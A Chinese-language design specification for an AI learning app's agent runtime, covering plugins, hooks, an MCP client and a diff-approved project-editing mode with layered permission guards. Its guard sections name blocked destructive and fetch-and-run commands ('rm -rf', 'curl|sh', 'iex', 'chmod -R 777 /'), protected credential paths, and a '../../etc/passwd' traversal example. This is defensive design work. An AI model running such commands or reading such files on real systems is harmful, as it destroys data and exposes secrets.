### 3.6 三层扩展工坊、6 事件有序钩子与轻量 MCP 客户端 `[部分落地]`

目的：为不同技术背景的用户提供分层扩展能力（零代码包、自然语言规则提案、开发者插件/自定义工具/钩子/MCP），并在不膨胀主对话前缀的前提下接入外部标准 MCP 工具。

- **触发**：用户进入「设置 → 扩展能力 / 开发者实验室」（[studio_harness_panel.js](../../frontend/js/studio_harness_panel.js)）管理插件、自定义工具、钩子或 MCP 服务器；或在对话与笔记生命周期中由 Harness 自动触发对应钩子与插件工具。
- **流程**：
  1. **三层扩展工坊与 7 个内置插件**（[plugins.py:16-441](../../backend/app/harness/plugins.py#L16-L441)、[api/harness.py:284-328](../../backend/app/api/harness.py#L284-L328)）：
     - 第一层（零代码学习包）：内置 3 个一键学习包（嵌入式寄存器速查、数学定理直觉反例、费曼口语自测），存于前端本地存储 `kw_zero_code_packs_v1` 并联动学习规则与闪卡。
     - 第二层（自然语言小工具提案）：[studio_harness_panel.js:377-495](../../frontend/js/studio_harness_panel.js#L377-L495) 生成规则提案，批准后调用 `POST /api/harness/skills` 落入 `skills` 表（当前静态试跑仅前端正则检查，缺真实后端校验接口，见 `KW-092`）。
     - 第三层（开发者插件与自定义工具）：内置 7 个插件（`knowledge-logic-dag`、`obsidian-bridge`、`euler-math-lab`、`cross-domain-prism`、`anki-fsrs-export`、`feynman-mirror` 默认启用，`strict-axiom-guard` 默认关闭），支持 JSON 清单导入导出（`GET /api/harness/plugins/{pid}/export`）与声明式自定义工具（`sympy` / `http` / `template`，`http` 强制走 `validate_safe_external_url` 且 `follow_redirects=False`）。
  2. **6 事件有序钩子**（[hooks.py:19-258](../../backend/app/harness/hooks.py#L19-L258)、[api/harness.py:213-233](../../backend/app/api/harness.py#L213-L233)）：覆盖 `session_start`、`before_tool`、`after_tool`、`after_turn`、`session_end`、`note_saved` 6 个事件与 9 个内置动作（`log`、`memory_ingest`、`auto_title`、`guard_terms`、`citation_check`、`expression_guard`、`session_summary`、`reindex_note`、`webhook`），按 `ord` 升序执行，`before_tool` 设置 `ctx.veto` 立即阻断后续钩子与工具执行；`hooks` 管理路由受本机回环中间件保护（非回环返回 403）。
  3. **轻量 MCP 客户端**（[mcp_client.py:1-437](../../backend/app/harness/mcp_client.py#L1-L437)、[api/system.py:351-377](../../backend/app/api/system.py#L351-L377)）：支持 `http`（Streamable HTTP JSON-RPC 2.0，兼容 JSON 与 `text/event-stream`）与 `stdio`（本地子进程行协议，`_sanitized_stdio_env()` 剥离全部敏感凭证环境变量）；协议版本 `2024-11-05`；探测成功缓存工具清单于 `settings.mcp_servers` 并注册为 `mcp:<server_id>:<tool_name>` 进入冷工具池；Provider 层 `_to_wire_tool_name()` 自动转义为 `mcp__<sid>__<tool>`（最长 64 字符）满足云模型正则规范；列表返回对敏感 Header 脱敏为 `***`。
- **用户可见效果**：设置页插件卡按三层标签清晰分区，可一键启停、改配置、导出 JSON；工具面板可按 `auto / ask / deny` 切换单个工具策略、在线填写参数试跑工具；MCP 面板新增服务器后点「探测工具」在数秒内展示发现工具数、延迟毫秒数与状态，或在失败时显示截断错误原因。
- **数据写回**：`plugins`、`custom_tools`、`tool_policies`、`hooks`、`skills`、`settings`（键 `mcp_servers`）。
- **验收标准**：`test_plugins_custom_tools_skills_and_preferences`、`test_mcp_stdio_end_to_end_and_api` 与 `test_mcp_stdio_env_sanitization_and_wire_tool_name` 全绿；非回环访问 `/api/system/mcp-servers` 与 `/api/harness/hooks` 均返回 HTTP 403。

---

### 3.7 「工程项目模式」单会话隔离、红绿差异确认与边做边教 `[部分落地]`

目的：让学习者在需要源码阅读或项目改造时按单次「工程项目模式」会话显式挂载本地项目并勾选目标文件，在写入硬盘前通过直观红绿差异对比卡确认后再落盘，同时全程提供本会话放行与一键撤回，并与日常学习及教学只读模式严格隔离。

- **触发**：用户在特定工程会话中点击对话「工程项目模式」入口（当前为工具栏「项目」按钮 / `+` 菜单「关联项目 · 边做边教」，收口后在纯净学习态隐藏并在开启工程模式会话时呈现），打开 [project_panel.js](../../frontend/js/project_panel.js) `openProjectWorkspaceModal()`；移动端离线态通过导入源码文件缓存至本机。
- **流程**：
  1. **单会话隔离绑定（Phase 2 迁移 · ADR 0003）**：
     - 实码现状（[project_workspace.py:25,81-153](../../backend/app/harness/project_workspace.py#L25)）：当前将 `active_project_workspace` 写入全局 `settings` 表，导致不同对话共享同一挂载工程目录。
     - Phase 2 校准目标：将 `active_project_workspace` 与用户勾选的受控文件清单（`selected_files`）迁入单个工程对话的 `sessions.meta`（`sessions.meta.active_project_workspace`），使普通学习会话零工程上下文注入、零磁盘写入风险，不同工程会话彼此互不串目录。
     - 绑定与导入方式维持三条路径：桌面原生 `POST /api/harness/project/pick`（本机回环限定）、手动路径/最近项目（最多 8 个）、浏览器/手机上传导入（`POST /api/harness/project/import` 或离线 `kw_local_project_cache_v1`）。
  2. **安全边界、模式硬禁用与敏感文件屏蔽**：`_is_forbidden_root()` 拦截磁盘根目录、Windows 系统目录及 POSIX 系统目录；`list_project_files()` 自动跳过 `IGNORED_DIRS`（30 个噪声目录）与 `IGNORED_FILE_EXTS`（45 类二进制扩展），单次目录树上限 `MAX_TREE_FILES = 1200`；D.4 `permissions.py` 第一层安全底线硬屏蔽 `.env`（仅放行 `.env.example`/`.sample`/`.template`/`.dist`）、私钥（`*.pem`/`*.key`/`id_rsa*`/`id_ed25519*`/`.ssh/`）与 `.git/`（含 `.git/config` 及 `.git/` 内部对象）；在 `tutor` / `quiz` / `reading`（及 `feynman`）模式下硬禁用磁盘工程修改工具。
  3. **三协作模式与上下文升热**（[project_workspace.py:584-627](../../backend/app/harness/project_workspace.py#L584-L627)、[agent.py:1578-1598](../../backend/app/harness/agent.py#L1578-L1598)）：
     - `co_build`（默认 · 边做边教）：按「设计意图与原理 → 最小精准修改 → 验证 + 1 分钟追问」三拍推进；升热 5 项项目工具（`list_project_files`、`search_project`、`read_project_file`、`edit_project_file`、`run_project_check`）。
     - `explain_only`（只看只教）：仅升热 3 项只读工具，后端在 `edit_project_file` 与 `run_project_check` 执行层抛 `PermissionError`。
     - `direct`（高效修改）：升热全部 5 项工具，修改验证后简明总结改动文件与要点。
  4. **红绿差异对比确认写盘、本会话放行与一键撤回**：
     - 面板支持 `GET /api/harness/project/tree`、`GET /api/harness/project/file`（默认读 260 行、单次上限 400 行、单文件读取上限 `512KB`）与「@引用」插回对话框；仅允许在用户显式勾选的文件范围或确认过的工程子集内提议修改。
     - **写前红绿差异确认卡（Phase 2 升级）**：AI 调用 `edit_project_file` 校验唯一匹配片段（`hits == 1`）并生成最多 160 行 Unified Diff 后，先向前端推送待确认红绿差异预览（删除行以红底 `-` 标示，新增行以绿底 `+` 标示，明确展示文件路径与变更行号），经用户点击「确认写盘」后方才写入磁盘并同步登记 `run_checkpoints`；支持勾选「本会话放行同类修改」（`scope="session"` 写入进程内 `_SESSION_GRANTS`）免重复弹窗，每次写盘后回答底部均挂出「↶ 撤回本轮修改」实现一键恢复原态。
     - 调用 `run_project_check` 在项目根目录执行验证命令（超时 `2–45s`，默认 `20s`，经 `_FORBIDDEN_CMD_RE` 与 D.4 安全护栏拦截高危破坏命令，stdout 限 `5000` 字 / stderr 限 `4000` 字）。
- **用户可见效果**：绑定成功后弹窗顶部显示项目名、协作模式徽标、技术栈芯片与源码文件数，下方提供文件树勾选与带行号代码预览双栏；对话中 AI 拟修改用户勾选的工程文件时，消息流先渲染清晰红绿对比卡片，确认写盘后立即更新本地文件并保留「↶ 撤回本轮修改」安全网；切回日常普通会话或切换至 `tutor`/`quiz`/`reading` 模式时项目写操作入口即刻收起或锁定。
- **数据写回**：实码现写入 `settings`（键 `active_project_workspace`、`recent_project_workspaces`），Phase 2 迁至 `sessions.meta.active_project_workspace`（`recent_project_workspaces` 保留为近期快捷历史）；本地项目文件或 `data_dir/workspace/projects/<name>/`、`run_checkpoints`；离线移动端写 `localStorage['kw_local_project_cache_v1']`。
- **验收标准**：`test_project_workspace_cobuild_tools_and_checkpoints` 验证系统目录拦截、`../` 越界拦截、`explain_only` 只读锁、Unified Diff 编辑、项目检查执行与一键撤回全通过；Phase 2 收口后新增单测验证「会话 A 绑定工程不污染会话 B」、「`tutor`/`quiz`/`reading` 拒改磁盘工程」、「`.env`/私钥/`.git/` 硬屏蔽」与「红绿对比卡确认前文件零改动」。

---

### 3.8 八大 Harness 工程护栏分级接入（Phase 2 落地 D.1–D.6，Phase 5 按需保留 D.7–D.8） `[规划中]`

目的：将已编写的 4 个独立护栏模块（含按 **ADR 0006** 升格至 Phase 2 的 `plan_state.py`）与可观测性体检体系接入主循环，消除长工具输出丢尾、代码写后盲错、末步断尾、粗粒度权限风险、长对话或跨端断链失忆等问题，同时保住日常单问轻量体验与冻结前缀 KV 缓存命中。

#### Phase 2（必做 · 幕后护栏与 `plan_state` 正式接入，日常单问零噪音）

- **触发**：会话初始化（D.1）、工具执行返回与代码写入后（D.2）、ReAct 步数/循环/思考强度判定时（D.3）、工具权限评估与红绿差异审批提交时（D.4）、用户或自动化门禁访问诊断接口时（D.5）、以及模型在 3 步及以上复杂学习或工程实战任务中维护多步计划或恢复压缩/跨端会话时（D.6）。
- **流程**：
  1. **D.1 分层指令自动发现**（[instructions.py](../../backend/app/harness/instructions.py)，当前独立未接线）：在 `context.py` 首轮构建 `frozen_prefix` 时调用 `discover_instructions(subject, project_root)`，按 `Vault/{KNOWWEAVE.md,_instructions.md} → Vault/<subject>/{KNOWWEAVE.md,_instructions.md} → project_root/{KNOWWEAVE.md,AGENTS.md,CLAUDE.md,.cursorrules} → .knowweave/rules/*.md`（最多 6 个子规则文件）顺序防越界扫描，单文件硬限 `900` 字、总长硬限 `1600` 字，冻结进静态前缀复用 KV 缓存；新增只读接口 `GET /api/harness/instructions`。
  2. **D.2 工具大输出溢写保尾 + 写后即时语法诊断（LSP-lite）**（[diagnostics.py](../../backend/app/harness/diagnostics.py)，当前独立未接线）：
     - 替换 `tools.py:295` 的尾部硬截断 `truncate_tokens(..., 2500)`，改为调用 `diagnostics.spill_if_large(..., max_tokens=2400)`：超 `2400` token 全文落盘 `data_dir/tool_outputs/<spill_id>.txt`（滚动保留最新 `MAX_SPILL_FILES = 200` 份），向模型返回「头 66% + 尾 28%（按 `target_chars = total * ratio * 0.88` 换算）+ `read_tool_output(spill_id=...)` 指针」，并扩展 `tools.py` `read_tool_output` 兼容 `spill_id` 与 `msg_id/call_id` 双路径回读。
     - 在 `edit_project_file` 与 `write_practice_file` 落盘后立即调用 `diagnostics.diagnose_code(path, content)`（支持 `.py` AST、`.json`、`.xml`/`.svg` 及 15 类花括号语言注释字符串感知括号配对），若 `ok=False` 将最多 3 条精确行列报错拼入工具返回，促使模型同轮自修。
  3. **D.3 优雅收尾 + 三模式死循环刹车 + 自适应思考路由**（改造 [agent.py](../../backend/app/harness/agent.py)）：
     - 末步 `step == max_steps - 1` 时剥离 `tools` 并注入汇总指令，确保模型整合已有工具观察输出完整收尾答复。
     - 死循环检测在现有同参 3 次基础上，扩展覆盖同工具连续报错 3 次（Error Thrashing）与 `A → B → A → B` 乒乓循环，触发后推送 `loop_detected` 并建议换路径或询问用户。
     - `reasoning_effort=auto` 时根据题目类型（数学推导/多文件排错/分步白板 vs 简单概念问答）细粒度映射思考深度，兼顾质量与首字响应。
  4. **D.4 4 层细粒度权限规则 + 红绿差异分级授权**（[permissions.py](../../backend/app/harness/permissions.py)，当前独立未接线）：
     - 在 `agent.py:1811` 以 `permissions.evaluate_permission()` 替代纯工具名 `get_effective_policy()`，按「1. 不可绕过安全护栏（拦截 `.env`（放行 `.env.example`/`.sample`/`.template`/`.dist`）、`*.pem`/`*.key`/`.ssh`/`.git/`（含 `.git/config` 及 `.git/` 内部路径）及 `rm -rf`/`Remove-Item -Recurse -Force`/`curl|sh`/`iex`/`git push --force`/`git reset --hard`/`chmod -R 777 /`）→ 2. 显式 Deny（含 `tutor`/`quiz`/`reading`/`feynman` 磁盘工程写入模式锁与用户 Glob Deny）→ 3. 会话级临时授权 `_SESSION_GRANTS`（上限 128 会话）→ 4. 参数级 Glob 规则（`ask` 优先于 `allow`，如 `run_project_check(pytest*)`、`edit_project_file(*.md)`）」依次裁决。
     - 扩展 `POST /api/chat/runs/{run_id}/approve` 支持 `scope: "once" | "session" | "always"` 与 `pattern`（由 `suggest_grant_pattern()` 生成），新增 `GET/PUT /api/harness/permission-rules`；前端 [chat_view.js:3995](../../frontend/js/chat_view.js#L3995) 权限卡对工程文件编辑同步渲染红绿差异对比，升级为「确认写盘（仅本次） / 本会话允许同类 / 永久允许同类 / 否决」按钮组。
  5. **D.5 可观测性诊断 + Harness Doctor + `eval_suite` 扩至 `28+` 项**：新增 `GET /api/harness/doctor`（巡检 DB WAL、FTS5、`kw_accel` C++ 核、MCP 探活、权限与规则、技能老化及 `frontend/` vs `mobile/www/` 资产哈希一致性）与 `GET /api/chat/sessions/{sid}/diagnostics`（单会话缓存命中率、Delta 省流、工具耗时分布与失败率）；将 [eval_suite.py](../../backend/app/harness/eval_suite.py) 离线确定性用例由当前 18 项扩充至 **`28+` 项**（补齐 D.1–D.4、`plan_state` 锚点续跑与缓存零击穿、分步白板不截断与多技能融合、工程红绿隔离、草稿箱全品拦截及 `memory` 写前硬闸不变量），并在开发者实验室提供一键运行评测按钮。
  6. **D.6 持久化多步任务清单 `plan_state.py`（ADR 0006 正式升格纳入 Phase 2）**（[plan_state.py](../../backend/app/harness/plan_state.py)，上限 `MAX_PLAN_STEPS = 12` 步，状态 `pending / in_progress / done / skipped / failed`）：
     - **末尾检查点锚点护缓存**：经 `format_plan_anchor()` 仅挂载在对话历史末尾检查点锚点（及压缩摘要检查点），零写入静态 `frozen_prefix` / `static` 系统前缀，保障 KV 提示缓存零击穿。
     - **日常单问隐身、3 步+任务轻量折叠**：普通 1–2 步日常问答保持完全隐身与零开销；仅在模型识别到 **3 步及以上复杂学习路径或工程项目实战改造** 时激活冷工具 `update_plan` 并推送 `plan_update` SSE，在对话页顶部渲染轻量可折叠步骤进度条（展示当前焦点 `focus` 与各步状态图标）。
     - **跨端及压缩断后续跑**：`plan_state` 随 `session.meta.plan_state` 持久化并通过跨端同步包（`knowweave-sync-v4`）流转至手机端或新设备；长对话触发 65%/80% 历史压缩或设备切换恢复后，仍能从末尾锚点精准接续当前未完结步骤与焦点。

#### Phase 5（按需 · 高阶多步编排）

- **触发**：仅在多分支批量变更澄清或并发专家协同场景下按需解锁启用。
- **流程**：
  7. **D.7 回合内结构化澄清（`ask_user_question`）**：在 `RunState` 新增问题挂起队列、推送 `question` SSE 与 `POST /api/chat/runs/{run_id}/answer`，仅在多分支批量变更前弹出 1–2 个单/多选题，普通启发式教学问答不触发。
  8. **D.8 并行专家子代理与后台任务取消**：规划新建 `backend/app/harness/subagents.py`，封装 `delegate_parallel_subsessions`（`asyncio.gather` 并发 2–4 个隔离角色子会话，硬限 `max_depth=1`）及 `POST /api/harness/tasks/{id}/cancel`。
- **用户可见效果**：日常单问与普通学习界面保持零多余控件；当任务展开至 3 步以上时对话顶部出现可折叠轻量进度条且跨端/压缩后不断链；AI 执行超长测试输出时完整保留末尾报错栈；AI 改错语法时本轮自动修正后再回复；工程写盘先呈红绿差异对比卡且可一键选「本会话允许同类」；开发者可在折叠实验室一键运行 Doctor 体检与 `28+` 项评测并查看绿/红明细。
- **数据写回**：`data_dir/tool_outputs/<spill_id>.txt`、`settings.permission_rules`、进程内 `_SESSION_GRANTS`、`session.meta.frozen_prefix`、`session.meta.plan_state`。
- **验收标准**：Phase 2 新增 `>=25` 项护栏单元测试全绿；`eval_suite.py` 离线 `28+` 项全部通过且耗时 `<1.5s`（含 `plan_state` 断后续跑与静态前缀 SHA-256 零漂移校验）；`pytest -q` 全量零回归。

---

## 4. 用户引导路径

### 4.1 冷启动路径（全新空库首次进入对话）

1. 用户完成入驻或跳过向导后从「今日」切换至「对话」，系统加载默认 `chat` 模式、通用助手人设、`hybrid_bc` 协议（10 项核心工具）与空历史状态。
2. 界面处于轻量学习态：输入栏上方仅呈现教学模式选择、资料库挂载、快捷技能与分步白板等核心学习控件（Phase 2 收口后普通会话默认隐藏工程项目与权限控件），`plan_state` 在日常单问下保持隐身。
3. 用户输入首个问题（例如「讲一下 Dijkstra 为什么对负权边失效」），系统仅向模型注入静态前缀 + 10 项核心工具 + 8 项内置技能精简目录，不注入任何本地项目信息或冷工具 Schema。
4. 首轮回答结束后，`auto_title` 钩子自动生成简洁会话标题，`memory_ingest` 与 `expression_guard` 后台完成记忆归档与表达抽检。

### 4.2 日常使用路径（多步 `plan_state`、多技能协同、内嵌代码题与单会话工程模式）

1. **多模式切换与 3 步+任务自动亮起 `plan_state`**：用户在对话顶栏将模式切为「引导式教学」或「费曼互换」，发送下一句时系统自动触发 `mode_switched` 事件宣告旧约束作废并生效新模式工具权限锁；当发起 3 步以上复杂学习或项目任务时，对话顶部展开轻量可折叠进度条实时跟踪当前焦点与完成态，并在长对话压缩或跨端接续后延续进度。需要插话纠偏时，在 AI 生成期间直接发送短句，状态条切为「已收到中途补充，正在调整方向…」并在步间无损注入。
2. **多技能协同与对话内嵌代码题**：用户同时勾选「分步白板」与「数学推导」「代码讲解」「资料精读」等技能时，回答流中并排呈现白板图解、深度文字推导与 `[n]` 出处；遇到 `quiz` 内嵌代码题卡片时可就地展开编辑代码并通过沙箱验算或点「请 AI 帮我看代码」追问。
3. **显式开启单会话「工程项目模式」与红绿差异确认**：用户在特定工程会话打开「工程项目模式」弹窗，选择或导入目录仅绑定至当前会话 `session.meta`，在文件树勾选目标文件并选「边做边教」（`co_build`）。AI 排查源码并调用 `edit_project_file` 时，先渲染直观红绿差异对比卡由用户确认写盘（可选「本会话放行同类修改」），写盘后支持 `run_project_check` 验证与回答底部「↶ 撤回本轮修改」一键还原；在 `tutor` / `quiz` / `reading` 模式下磁盘工程修改保持锁定。
4. **配对手机远控沙箱与进阶工坊**：已通过扫码配对并持有效加密信封的手机端，可在代码题卡片中触发电脑桌面隔离沙箱内的 `/api/harness/code/check` 跑多语言验算；进阶用户可在「设置 → 开发者实验室」管理扩展、MCP 服务器、权限规则与运行 Doctor / `eval_suite` 体检。

### 4.3 异常与空态路径

1. **未绑定项目调用项目工具**：AI 尝试读取或编辑项目文件时，后端返回明确引导「当前会话未关联本地项目文件夹。请先开启工程项目模式并选择一个本地文件夹」，不触发异常崩溃。
2. **绑定非法系统目录、路径越界或触及受保护敏感路径**：用户输入 `C:\`、`C:\Windows`、`../../etc/passwd`，或模型尝试读取/修改 `.env`、私钥与 `.git/` 时，后端立即返回 HTTP `400` 或 Layer 1 安全拦截原因，前端弹出红色提示并保护宿主凭证与版本库。
3. **工具超时或上游模型瞬态故障**：单工具超过超时上限自动熔断并返回可读降级提示引导模型换轻量方式推进；上游模型出现 429/502/503 时自动重试 2 次并尝试降级备选模型；遇 401 鉴权错误立即中止并提示前往「设置 → 模型服务」核对密钥。
4. **红绿差异审批超时或用户否决**：`ask` 审批等待 300s 超时或用户点击否认时，工具跳过写盘并将原因反馈模型，本地工程文件零改动，模型继续用讲解与示范代码推进。
5. **移动端离线无后端态**：手机未连接电脑时，项目面板自动切换为本地暂存模式（`kw_local_project_cache_v1`），允许导入源码文件预览与「@引用」贴入对话框直连云端大模型，明确告知非 JS 语言需在电脑配对后于隔离沙箱运行编译检查。

---

## 5. 耦合契约

本节仅声明允许的跨模块接口、事件与数据方向；全部越界限制条目均集中于第 7 节并在下表中按 `L-xx` 引用。

| 通信方向 | 允许的接口 / 函数 / 事件契约 | 数据流向与权威归属 | 越界限制引用 |
|---|---|---|---|
| **对话前端 ↔ Harness 运行时** | `POST /api/chat/sessions/{sid}/{send,regenerate,edit}`（SSE 流含 `plan_update`、`permission` 红绿 diff 载荷）；`POST /api/chat/runs/{run_id}/{cancel,approve,steer,revert}`；`GET /api/chat/runs/{run_id}/checkpoints`；`POST /api/harness/code/check` | 前端消费 SSE 与红绿差异卡、内嵌代码题卡；运行态由后端 `agent.RUNS`、`sessions.meta.plan_state` 与 `run_checkpoints` 权威管理 | `L-03`、`L-05`、`L-06`、`L-08` |
| **Harness ↔ 全站 AI 任务（01/02/04/11/12）** | `assembler.build_scenario_prompt(scenario, task_payload, slots, ...)`；`prompts.build_static(...)`；`expression.sanitize_learner_text(...)` | 全站包括 `api/media.py` 与 `tutor`/`feynman`/`reading` 场景均经 `T1–T5` 物理白名单装配并记录 `blocked_slots` | `L-01`、`L-02`、`L-12` |
| **Harness ↔ 记忆与上下文（06）** | `context.build()` 输出 `learner_static`、`frozen_memory_static`、`dynamic`、`memory_tools`；`hooks.memory_ingest` 写入事件并调用 `context.invalidate(sid)` | 记忆策略与容量反压归专项 06，Harness 负责静态前缀冻结、末尾 `plan_state` 锚点及工具权限裁决 | `L-03`、`L-04`、`L-07` |
| **Harness ↔ 知识库与联网（07/08）** | 冷工具 `search_kb`、`web_search`、`web_fetch`；检索命中通过 `ToolContext.add_source()` 统一编号登记 | 检索与抓取策略归专项 07/08；Harness 管控云端 `allow_cloud` 过滤、超时与配对解锁 | `L-03`、`L-10`、`L-13` |
| **Harness ↔ 模型路由与预算（09）** | `providers.registry.llm_by_id()`、`llm_for()`、`record_trace()`；`openai_compat` / `anthropic` 线缆工具名映射 `_to_wire_tool_name()` | 模型连接、双轨预算与后台本地模型锁归专项 09；Harness 提供排序工具表、静态前缀与预算设置项 | `L-03`、`L-09`、`L-16` |
| **Harness ↔ 今日与知识网（01/03）** | 轮末 `_sync_chat_to_daily_and_graph()` 经 `graph.record_concept_event()` 与 `planner` 写入并推送 SSE `daily_dirty`；冷工具 `adjust_today_plan` / `add_to_parking` | 掌握度真相源归知识网，计划真相源归 `planner`；Harness 仅通过公开函数写入 | `L-01`、`L-11` |
| **Harness ↔ 笔记与练习代码沙箱（02/04）** | `vault.store`（含 `is_private_path` 校验）与草稿箱审核接口；`code_runner.run_code_sandbox` / `write_workspace_file`；写前必调 `checkpoints.record_*_before` | 笔记真相源在磁盘 `vault/`（AI 产物经草稿箱确认入库），沙箱执行归 `code_runner`，Harness 管控写前快照与权限 | `L-05`、`L-08`、`L-10`、`L-14` |
| **Harness ↔ 跨端加密互联（17/18）** | `knowweave-sync-v4` 同步 `session.meta.plan_state`；配对设备持有有效 `kwdev_*` 令牌与加密信封触发隔离沙箱 `POST /api/harness/code/check` | 跨端仅经配对加密信封传输白名单设置与沙箱代码校验，沙箱外主机命令与未认证来源一律返回 `403` | `L-03`、`L-09`、`L-16` |
| **设置工坊前端 ↔ Harness 配置 API** | `/api/harness/{settings,protocols,presets,personas,templates,skills,hooks,tools,plugins,commands,traces,project*,instructions,permission-rules,doctor}`；`/api/system/{mcp-servers*,harness/eval}` | 配置持久化于 SQLite `settings` 及 Harness 配置表，敏感本地路由受回环与配对安全边界保护 | `L-06`、`L-08`、`L-09`、`L-15` |

---

## 6. 可调参数

以下参数全部核对自当前仓库源码并标明精确定义位置：

| 参数名 | 定义位置（文件:行） | 默认值与范围 | 暴露层级 | 调整影响 |
|---|---|---|---|---|
| `max_steps` | [seed.py:8](../../backend/app/harness/seed.py#L8)、[agent.py:1654](../../backend/app/harness/agent.py#L1654) | 默认 `6`（建议范围 `1–16`，当前代码未做强钳位） | 设置 → 上下文护栏（阶段 3 收进开发者折叠） | 单轮 ReAct 工具循环最大步数；调高支持更复杂项目排错，调低压缩耗时与费用 |
| `harness_protocol` | [seed.py:27](../../backend/app/harness/seed.py#L27)、[protocol.py:48](../../backend/app/harness/protocol.py#L48) | 默认 `hybrid_bc`（`hybrid_bc` / `baseline_a` / `progressive_b` / `strict_schema_c`） | 设置 → 技能与协议（开发者实验室） | 切换暴露的核心工具数、严格 JSON Schema 与技能披露方式，直接影响 KV 缓存与首轮开销 |
| `context_budget` | [seed.py:9](../../backend/app/harness/seed.py#L9)、[agent.py:1635](../../backend/app/harness/agent.py#L1635) | 默认 `16000`（按模型窗口 `×0.72` 上限自动缩放） | 设置 → 上下文护栏 | 单轮输入总 Token 预算，决定历史保留轮次与检索摘录容量 |
| `compact_threshold` / `keep_tool_results` | [seed.py:23-24](../../backend/app/harness/seed.py#L23-L24)、[agent.py:995,1025](../../backend/app/harness/agent.py#L995-L1025) | `0.8`（微压缩 `0.65`） / `2` 轮 | 后端配置 / 开发者参数 | 控制旧工具输出预修剪与 6 栏全量历史压缩触发阈值，平衡长对话保真度与 KV 缓存稳定 |
| `auto_code_reflection` / `max_code_reflections` | [seed.py:28-29](../../backend/app/harness/seed.py#L28-L29)、[agent.py:1655,1711](../../backend/app/harness/agent.py#L1655) | `False` / `2`（硬上限 `min(2, max(0, v))`） | 开发者配置 / 会话级设置 | 控制代码围栏运行失败后是否自动喂回沙箱报错并重修，以及最多重试次数 |
| `SKILL_MAX_CHARS` / `SKILL_STALE_DAYS` / `SKILL_ARCHIVE_DAYS` | [protocol.py:17-19](../../backend/app/harness/protocol.py#L17-L19) | `2400` 字 / `14` 天 / `30` 天 | 代码常量（`curate` 接口可传天数） | 控制程序性技能单条长度上限与自动标陈旧/归档周期，防止技能库无限膨胀 |
| `TOOL_TIMEOUTS`（及默认超时） | [tools.py:70-91](../../backend/app/harness/tools.py#L70-L91) | 默认 `15s`；math `12s`；web `18s`；code/MCP `20s`；project check `45s`；subsession `60s` | 代码常量 | 防止慢工具或挂起子进程拖死整轮 ReAct 流 |
| `MAX_SUBAGENT_DEPTH` | [tools.py:683](../../backend/app/harness/tools.py#L683) | `1`（不可调高） | 硬编码安全常量 | 限制专家子会话最大委派深度，防止递归嵌套与费用失控 |
| `active_project_workspace`（工程工作区绑定） | [project_workspace.py:25](../../backend/app/harness/project_workspace.py#L25)（实码存全局 `settings`） | 实码为全局单值；Phase 2 目标迁移至 `sessions.meta.active_project_workspace`（含 `selected_files`） | 对话 → 工程项目模式弹窗 | 实现工程项目模式按单会话物理隔离，避免跨会话与日常学习污染 |
| `teach_mode`（项目工作台） | [project_workspace.py:28](../../backend/app/harness/project_workspace.py#L28) | 默认 `co_build`（`co_build` / `explain_only` / `direct`） | 对话 → 工程项目模式弹窗 | 控制本地项目实战的教学介入程度与读写工具是否放行 |
| `MAX_READ_FILE_BYTES` / `MAX_SEARCH_FILE_BYTES` / `MAX_TREE_FILES` | [project_workspace.py:45-47](../../backend/app/harness/project_workspace.py#L45-L47) | `512KB` / `384KB` / `1200` 文件 | 代码常量 | 限制本地项目单文件读取、全文检索扫描体积与目录树上限，保护内存与响应速度 |
| `MAX_TOTAL_INSTRUCTION_CHARS` / `MAX_SINGLE_FILE_CHARS` | [instructions.py:20-21](../../backend/app/harness/instructions.py#L20-L21) | `1600` 字 / `900` 字（D.1 Phase 2 待接入） | 开发者常量 | 限制分层 `KNOWWEAVE.md` / `AGENTS.md` 等规则文件总长度，避免挤占前缀预算 |
| `SPILL_TOKEN_THRESHOLD` / `MAX_SPILL_FILES` | [diagnostics.py:20-21](../../backend/app/harness/diagnostics.py#L20-L21) | `2400` tokens（留头 66% + 尾 28%） / `200` 份（D.2 Phase 2 待接入） | 开发者常量 | 控制工具大输出触发落盘溢写的门槛与磁盘滚动保留份数 |
| `permission_rules` | [permissions.py:17](../../backend/app/harness/permissions.py#L17) | 默认 `[]`（Glob 规则 `allow / ask / deny`，D.4 Phase 2 待接入） | 设置 → 开发者权限中心（D.4） | 细粒度控制高频安全命令或特定扩展名文件自动放行与拦截 |
| `MAX_PLAN_STEPS` | [plan_state.py:16](../../backend/app/harness/plan_state.py#L16) | `12` 步（D.6 · Phase 2 正式纳入；3 步+任务顶部折叠，挂末尾锚点） | 对话顶部可折叠条（≥3 步触发） | 限制单会话持久化任务清单步数上限并保证压缩及跨端续跑 |
| `daily_usd_limit` / `daily_call_limit` / `aux_use_paid_model` | [registry.py:1199-1201](../../backend/app/providers/registry.py#L1199-L1201)、[studio_harness_panel.js:1587-1589](../../frontend/js/studio_harness_panel.js#L1587-L1589) | `0`（不限） / `0` / `True`（注意：当前 `seed.py` 漏列，见第 11 节 P0 修复） | 设置 → 上下文与费用护栏 | 触发后台辅助任务熔断与付费主模型借用开关 |

---

## 7. 限制与约束

本节集中收口本子方案相关的全部禁止事项、反例、性能上限、平台边界与已拍板的用户定稿决策（含 2026-12-07 至 2026-12-13 定稿）。

- **`L-01` 模板先于功能与 4 层正交优先级（2026-12-11 / 2026-12-13 校准）**：全站所有 LLM 调用必须声明归属 `T1–T5` 物理白名单模板之一并经 `assembler.py` 装配，严禁业务模块私拼 Prompt（包含消除 [api/media.py](../../backend/app/api/media.py) `/generate` 等旁路，并补齐 `tutor`/`feynman`/`reading` 只读场景注册），严禁向 `T2`（测评校验）/`T3`（资产沉淀）/`T5`（纯工具提取）泄露聊天记忆与口头习惯；规则裁决严守 `L1 > L2 > L3 > L4`，严禁 L3 人设或 L2 习惯覆盖 L1 教学模式边界。原因：跨任务上下文泄漏会导致出题泄密、笔记带口语腔与费曼抢讲。检查方式：`test_context_architecture.py` 与 `eval_suite.py` 校验 `blocked_slots`、全路由白名单覆盖与 L1–L3 冲突矩阵。
- **`L-02` 表达规范统一与零装饰符号（2026-12-07 / 2026-12-08 定稿）**：非 `T5` 场景统一加载 `SYSTEM_EXPRESSION_RULES` 并经 `expression.sanitize_learner_text()` 清洗，禁止输出彩色 Emoji、审计腔/工单腔、装饰括号（`【】`/`「」`/`［］`）与模型商硬编码称呼；周报与非对话结构化输出必须剥离 `<think>`，对话内思考与工具执行合并进纯灰可折叠区。原因：保持自然口语中文教学质感。检查方式：`eval_suite.py` `expr_no_audit_jargon` 与静态词表扫描。
